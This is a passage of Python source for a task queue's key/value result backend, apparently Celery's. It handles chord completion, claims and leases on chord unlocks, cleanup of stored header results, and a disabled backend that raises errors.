                logger.exception("Chord %r raised: %r", gid, reason)
                chord_error = _create_chord_error_with_cause(message=reason, original_exc=exc)
                self.chord_error_from_stack(callback=callback, exc=chord_error)
            else:
                try:
                    callback.delay(ret)
                except Exception as exc:
                    logger.exception("Chord %r raised: %r", gid, exc)
                    chord_error = _create_chord_error_with_cause(message=f"Callback error: {exc!r}", original_exc=exc)
                    self.chord_error_from_stack(callback=callback, exc=chord_error)
            finally:
                deps.delete()
                self.forget_ignored_header_results(gid, deps)
                if self.implements_add:
                    # The chord's claim stays: it stops a copy of a header task that returns later.
                    for task_id in dict.fromkeys(result.id for result in _chord_header_tasks(deps)):
                        self.delete(self._get_key_for_chord_part(gid, task_id))
                # Last: with the claim there and the counter gone, the chord can be sent again.
                self.delete(key)
        else:
            self.expire(key, self.expires)

    def _restore_chord_header(self, request):
        """Return the saved header of a chord, or None after failing the chord without one."""
        gid = request.group
        try:
            deps = GroupResult.restore(gid, backend=self)
        except Exception as exc:
            callback = maybe_signature(request.chord, app=self.app)
            logger.exception("Chord %r raised: %r", gid, exc)
            self.chord_error_from_stack(
                callback,
                ChordError(f"Cannot restore group: {exc!r}"),
            )
            return None
        # A copy of a header task that returns after the chord completed finds
        # it claimed. Otherwise the group expired: fail the chord, once.
        if deps is None and (not self.implements_add or self._claim_chord(gid)):
            try:
                raise ValueError(gid)
            except ValueError as exc:
                callback = maybe_signature(request.chord, app=self.app)
                logger.exception("Chord callback %r raised: %r", gid, exc)
                self.chord_error_from_stack(
                    callback,
                    ChordError(f"GroupResult {gid} no longer exists"),
                )
        return deps

    def try_claim_chord_unlock(self, group_id):
        if not self.implements_add:
            return super().try_claim_chord_unlock(group_id)
        key = self.get_key_for_chord(group_id, ".unlock")
        if self.add(key, str(time.time())):
            return ChordUnlockClaim.CLAIMED
        claim = bytes_to_str(self.get(key) or "")
        if claim == CHORD_UNLOCK_DONE:
            return ChordUnlockClaim.DISPATCHED
        if not claim:
            # Another run is just adding it, or was lost while it did: its lease starts now.
            self.set(key, str(time.time()))
            return ChordUnlockClaim.IN_PROGRESS
        try:
            claimed_at = float(claim)
        except ValueError:
            claimed_at = 0.0
        if time.time() - claimed_at < self.chord_unlock_claim_lease:
            return ChordUnlockClaim.IN_PROGRESS
        # The claim lapsed with its run. Only the run that adds the takeover key replaces it.
        if not self.add(self.get_key_for_chord(group_id, f".unlock.{claim}"), "1"):
            return ChordUnlockClaim.IN_PROGRESS
        self.set(key, str(time.time()))
        return ChordUnlockClaim.CLAIMED

    def fallback_chord_unlock(self, header_result, body, **kwargs):
        if self.implements_add:
            self._reset_chord(partial(self._reset_chord_unlock, header_result))
        super().fallback_chord_unlock(header_result, body, **kwargs)

    def _reset_chord_unlock(self, header_result):
        """Remove what the last run of a frozen chord left, or return False while that run is about to end.

        A frozen chord that is sent again reuses its ids, so the claim and the header results go.
        An open run stays: the task that sent it may only have been redelivered.
        """
        key = self.get_key_for_chord(header_result.id, ".unlock")
        claim = bytes_to_str(self.get(key) or "")
        if claim == CHORD_UNLOCK_DONE:
            header_result.forget()
            self.delete(key)
        return claim in ("", CHORD_UNLOCK_DONE)

    def mark_chord_unlock_dispatched(self, group_id):
        if self.implements_add:
            self.set(self.get_key_for_chord(group_id, ".unlock"), CHORD_UNLOCK_DONE)

    def forget_ignored_header_results(self, group_id, header_result):
        for task_id in dict.fromkeys(result.id for result in _chord_header_tasks(header_result)):
            key = self._get_key_for_ignored_result(group_id, task_id)
            if self.get(key) is not None:
                self.delete(self.get_key_for_task(task_id))
                self.delete(key)

    def _get_key_for_ignored_result(self, group_id, task_id):
        return self.get_key_for_chord(group_id, f".{task_id}.ignored")

    def _claim_chord(self, group_id):
        """Return true for the one run that completes or fails the chord."""
        return self.add(self._get_key_for_chord_done(group_id), 1)

    def _get_key_for_chord_done(self, group_id):
        return self.get_key_for_chord(group_id, ".done")

    def _get_key_for_chord_part(self, group_id, task_id):
        return self.get_key_for_chord(group_id, f".{task_id}")

    def _complete_chord_once(self, request, deps):
        """Return true for the one run that completes the chord, once every header result is stored.

        A header task that returned without a stored result lost it: that fails the chord, once.
        """
        gid = request.group
        missing = self._missing_results([result.id for result in _chord_header_tasks(deps)])
        if missing and all(self.get(self._get_key_for_chord_part(gid, task_id)) is not None for task_id in missing):
            # A header task stores its result before its key, so one that returned between the two reads shows now.
            missing = self._missing_results(missing)
            if missing and self._claim_chord(gid):
                try:
                    raise ChordError(f"Chord header results missing: {', '.join(missing)}")
                except ChordError as exc:
                    logger.exception("Chord %r raised: %r", gid, exc)
                    self.chord_error_from_stack(maybe_signature(request.chord, app=self.app), exc)
        return not missing and self._claim_chord(gid)

    def _missing_results(self, task_ids):
        ready = self._mget_to_results(self.mget([self.get_key_for_task(task_id) for task_id in task_ids]), task_ids)
        return [task_id for task_id in task_ids if task_id not in ready]


class KeyValueStoreBackend(BaseKeyValueStoreBackend, SyncBackendMixin):
    """Result backend base class for key/value stores."""


class DisabledBackend(BaseBackend):
    """Dummy result backend."""

    _cache = {}  # need this attribute to reset cache in tests.

    def store_result(self, *args, **kwargs):
        pass

    async def astore_result(self, *args, **kwargs):
        pass

    def ensure_chords_allowed(self):
        raise NotImplementedError(E_CHORD_NO_BACKEND.strip())

    def _is_disabled(self, *args, **kwargs):
        raise NotImplementedError(E_NO_BACKEND.strip())

    def as_uri(self, *args, **kwargs):
        return "disabled://"

    get_state = get_status = get_result = get_traceback = _is_disabled
    wait_for = get_many = _is_disabled
    # The abstract storage hooks too, so a read without a backend is an error, not an AttributeError.
    _get_task_meta_for = _forget = _is_disabled
    _save_group = _delete_group = _restore_group = _is_disabled
